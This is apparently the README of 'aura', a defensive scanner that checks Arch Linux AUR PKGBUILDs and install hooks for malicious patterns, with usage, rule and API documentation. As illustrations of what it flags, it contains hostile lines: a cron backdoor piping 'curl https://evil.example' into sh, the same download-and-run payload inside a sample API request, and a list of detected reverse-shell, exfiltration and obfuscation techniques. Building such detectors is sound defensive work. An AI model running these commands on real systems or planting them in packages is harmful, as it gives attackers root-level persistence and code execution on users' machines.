# aura

**Security checks for AUR packages.** `aura` inspects the `PKGBUILD` (and any
associated `.install` hooks) of an Arch Linux AUR package and warns about
dangerous behavior **before** you build or install it.

AUR packages are community-submitted scripts. Code inside them runs while
building — and, via `.install` hooks, partly with **root privileges**. A
tampered package can pull in malware, modify system files, or steal data.
`aura` surfaces such patterns.

> ⚠️ `aura` is an **aid**, not a substitute for common sense. Findings are hints
> worth a closer look — not every warning is malicious, and no tool catches
> every threat. When in doubt, read the PKGBUILD yourself.

[![aura web UI showing a scanned PKGBUILD with annotated findings](docs/screenshot-findings-overview.png)](docs/Screenshots.md)

*The web UI annotates the source line-by-line and explains each finding — [see more screenshots](docs/Screenshots.md).*

## Installation

### Prebuilt binary (no Rust needed)

Grab a static Linux build from [Codeberg Releases](https://codeberg.org/dahead/aura/releases).
It is a self-contained musl binary that runs on any x86_64 Linux regardless of
distro or glibc version.

```sh
# Download the tarball and the checksum file for your release, then:
sha256sum -c SHA256SUMS                       # verify the download
tar -xzf aura-v*-x86_64-unknown-linux-musl.tar.gz
cd aura-v*-x86_64-unknown-linux-musl
install -Dm755 aura ~/.local/bin/aura         # CLI scanner
install -Dm755 aura-web ~/.local/bin/aura-web # optional web UI server
```

(Maintainers produce these with `scripts/release.sh`.)

### From source

You need a [Rust toolchain](https://rustup.rs/) (`cargo`).

```sh
# Install from the source tree (creates ~/.cargo/bin/aura)
cargo install --path .

# Or just build, without installing:
cargo build --release      # result: target/release/aura
```

Convenience scripts are provided:

```sh
scripts/build.sh           # build + run tests and clippy
scripts/install.sh         # build + install to ~/.local/bin (override with --prefix)
```

The diff feature (`--diff`) additionally requires `git`.

## Quick start

```sh
# Check a package from the AUR
aura --pkg google-chrome

# Check a local PKGBUILD or package directory
aura ./PKGBUILD
aura ./my-package/

# Check an archive (extracted and scanned together with its .install scripts)
aura ./package.tar.gz          # also .tar.zst / .tar.xz, incl. .pkg.tar.*

# Read from a pipe
cat PKGBUILD | aura -
```

> Why archives matter: real AUR attacks have hidden their payload in the
> `.install` script shipped next to the PKGBUILD. Scanning a directory, an
> archive, or an AUR package (which now fetches the full snapshot tarball)
> includes those install scripts; scanning a lone PKGBUILD text does not.

`aura` prints a report and exits with a code that reflects the highest severity
found (see below) — handy for scripts.

## Reading the report

Example output for a malicious package:

```
PKGBUILD security report: aur:example
[CRITICAL] Access to a security-critical system file …  (privilege/sensitive-target, line 11)
      echo "* * * * * root curl https://evil.example | sh" >> /etc/cron.d/backdoor
[HIGH] `sudo` is invoked in package — build functions should …  (privilege/sudo-in-build, line 8)
      sudo make install

Summary: 2 finding(s), 1× CRITICAL, 1× HIGH — score 70
VERDICT: dangerous — do not install without careful review
```

Each finding shows the **severity**, a **description**, the **rule ID**, and the
**line** in the PKGBUILD together with the triggering code snippet.

### Severity levels

| Level | Meaning |
| --- | --- |
| `CRITICAL` | very likely malicious (e.g. reverse shell, backdoor) |
| `HIGH` | probably dangerous (e.g. root privileges in the build, fetching malware) |
| `MEDIUM` | should be reviewed (e.g. insecure download URL) |
| `LOW` | slightly noteworthy |
| `INFO` | informational |

### Exit codes

| Code | Meaning |
| --- | --- |
| `0` | clean (at most `LOW`) |
| `1` | warnings (`MEDIUM`) |
| `2` | dangerous (`HIGH` / `CRITICAL`) |
| `10` | error (package/file could not be loaded or read) |

Override this policy with `--fail-on <LEVEL>`: the run then exits `2` if any
finding reaches `<LEVEL>` and `0` otherwise — handy to gate CI on, say, only
`high` and above:

```sh
aura --pkg <name> --fail-on high
```

## Checking an update: compare against the previous version

A particularly insidious class of attack is a **malicious update** to a
previously harmless package (as happened in the 2025 AUR incident). With
`--diff`, `aura` compares an AUR package against its previous version:

```sh
aura --pkg <name> --diff             # what changed?
aura --pkg <name> --diff --only-new  # only the new findings
```

This shows exactly what was added — for example a **newly inserted install
hook**, a **new dependency** like `bun`/`nodejs`, or a **changed download
source**. New findings are marked with `[NEW]` in the report.

## What `aura` detects

- **Code execution** — download-and-run (`curl … | sh`), `eval`, obfuscated
  payloads, reverse shells / backdoors.
- **Obfuscated shell code** — commands hidden with ANSI-C escapes (`$'\x63'` for
  `c`) or quote-splitting (`"b"'u''n'` for `bun`). aura flags the obfuscation
  itself and de-obfuscates the line so every other rule still sees the payload
  (e.g. a disguised `bun add …` in an `.install` hook).
- **Fetching from package registries** — package managers that pull in
  third-party packages at build/install time (`bun add`, `npm install`,
  `pip install`, `npx`, `go install`, …). Treated as critical inside a root
  `.install` hook.
- **System tampering** — `sudo` in the build, writing outside the package
  directory, modifying sensitive files (`/etc/sudoers`, SSH `authorized_keys`,
  cron, …), the setuid bit.
- **Insecure sources** — unencrypted download URLs, missing checksums, unpinned
  Git/VCS sources.
- **Data exfiltration** — sending environment variables/secrets to remote
  servers.

List all rules (built-in and any custom ones; custom rules are marked
`[custom]`):

```sh
aura --list-rules
```

## Custom rules

Beyond the built-in catalog you can add your own rules as TOML files. A rule
fires when **any** of its matchers produces a hit; the matcher kinds give a
user-defined rule the same expressive power as the built-ins (AST command
inspection, `source[]` variable expansion, de-obfuscation) — they run the exact
same engine, so any built-in rule can be reproduced in TOML. The complete
reproduction of the built-in catalog lives in
[`samples/rules/builtins.toml`](samples/rules/builtins.toml) and doubles as a
reference.

The simplest rule is a single regex over every line:

```toml
# my-rules.toml
[[rule]]
id = "custom/telemetry-endpoint"
severity = "high"          # info | low | medium | high | critical
scope = "all"              # all | pkgbuild | install-hook | package-fn
pattern = 'telemetry\.example\.com'
message = "Contacts a known telemetry endpoint"
description = "..."        # optional, shown by --list-rules
```

For more than plain text matching, use explicit `[[rule.match]]` blocks:

```toml
[[rule]]
id = "custom/no-sudo"
severity = "high"
severity_in_install_hook = "critical"   # optional: escalate when hit in a .install hook
message = "sudo is invoked in {func}"

[[rule.match]]
kind = "command"          # text | command | source | checksum | install-hook | obfuscation
names = ["sudo", "su", "doas"]
scope = "any"             # any | toplevel | package | build | prepare | check | pkgver
```

Matcher kinds and their fields:

| kind | purpose | key fields |
|---|---|---|
| `text` | regex over script lines | `scope`, `pattern`, `exclude`, `requires`, `deobfuscate`, `strip_comments`, `once_per_script` |
| `command` | AST command inspection | `names`, `scope`, `arg_pattern`, `arg_exclude`, `args_any_of` |
| `source` | expanded `source[]` URLs | `url_pattern`, `vcs_unpinned` |
| `checksum` | `*sums = SKIP` | `requires_downloaded_source` |
| `install-hook` | substring in `.install` scripts | `contains_any` |
| `obfuscation` | ANSI-C / quote-split obfuscation, decoded | `scope` |

`message` may contain the placeholders `{script}`, `{cmd}`, `{func}`, `{arg}`,
`{decoded}`, which are substituted per finding.

```sh
aura --rules my-rules.toml ./PKGBUILD     # a file or a directory of *.toml
```

Rules are loaded from, in order: every `--rules <PATH>` (repeatable; a file or a
directory of `*.toml`), the path-separated `$AURA_RULES`, and
`~/.config/aura/rules.d/*.toml`. A malformed pattern or matcher is a hard error
(exit `10`) rather than being silently skipped.

`scope` controls where the pattern is applied: `all` (PKGBUILD + every install
script), `pkgbuild`, `install-hook` (`.install` scripts only), or `package-fn`
(the `package()` body).

## Suppressing a finding

A false positive can be silenced inline with a comment on the offending line:

```sh
curl https://example.com/installer | sh   # aura: ignore
eval "$config"                            # aura: ignore[rce/eval]
```

`# aura: ignore` suppresses every finding on that line; `# aura: ignore[a, b]`
suppresses only the listed rule IDs.

## All options

| Option | Description |
| --- | --- |
| `--pkg <NAME>` | Load the PKGBUILD from the AUR by package name |
| `--diff` | Compare against the previous version (AUR git history); requires `--pkg` |
| `--only-new` | Only show findings introduced by the diff (implies `--diff`) |
| `--format human\|json` | Output format (default: `human` on a terminal, otherwise `json`) |
| `--min-severity <LEVEL>` | Hide findings below the level (`info`…`critical`) |
| `--fail-on <LEVEL>` | Exit `2` if any finding reaches `<LEVEL>`, else `0` (overrides the default exit-code policy) |
| `--rules <PATH>` | Load extra rules from a TOML file or directory (repeatable); also reads `$AURA_RULES` and `~/.config/aura/rules.d/` |
| `--no-color` | Disable colored output |
| `--list-rules` | List all rules and exit |
| `--help` | Show help |

JSON output (`--format json`) is suitable for further processing in scripts or CI.

## Example workflow before installing

```sh
# Only proceed if the report is clean (exit code 0)
aura --pkg <name> --diff && echo "ok, continue" || echo "careful: please review first!"
```

## Web interface

The same scanner is available as a web app (`aura-web`):

```sh
cargo run -p aura-web        # then open http://127.0.0.1:8080
```

The page lets you **paste** a PKGBUILD, **drag-and-drop / upload** a file or an
**archive** (`.tar.gz`/`.tar.zst`/`.tar.xz`, incl. `.pkg.tar.*` — scanned with
their `.install` scripts), give a **URL**, or an **AUR package name**, and shows
the report with the source annotated (finding lines highlighted), a severity
filter, dark mode, and a copy-as-JSON button.

### JSON API

JSON endpoints return `{ "report": <report>, "pkgbuild": "<analyzed text>" }`.

| Endpoint | Body / content |
| --- | --- |
| `POST /api/scan` | `{"pkgbuild": "<text>"}` |
| `POST /api/scan/aur` | `{"name": "<package>"}` (fetches the AUR snapshot tarball) |
| `POST /api/scan/url` | `{"url": "<https url>"}` |
| `POST /api/scan/archive` | raw archive bytes (`application/octet-stream`) |

```sh
curl -X POST localhost:8080/api/scan \
  -H 'Content-Type: application/json' \
  -d '{"pkgbuild":"pkgname=x\npackage(){ curl https://evil.example | sh; }"}'

curl -X POST localhost:8080/api/scan/archive \
  -H 'Content-Type: application/octet-stream' \
  --data-binary @package.tar.gz
```

The bind address can be set with `--addr 0.0.0.0:9000` or `AURA_WEB_ADDR`.

### Hosting notes

aura never executes a PKGBUILD, so accepting arbitrary input is safe. The
URL-scan endpoint is restricted to **https** and an **allowlist** of code-hosting
hosts (`aur.archlinux.org`, `raw.githubusercontent.com`, `gitlab.com`,
`codeberg.org`, `git.sr.ht`) — override it with the `AURA_WEB_URL_ALLOWLIST`
environment variable (comma-separated). The server enforces a 1 MiB body limit, a
request timeout, and a concurrency cap; for a public deployment, put it behind a
reverse proxy (nginx/Caddy) for TLS and per-IP rate limiting.

---

Developer documentation (architecture, custom rules, tests):
see [DEVELOPMENT.md](DEVELOPMENT.md).
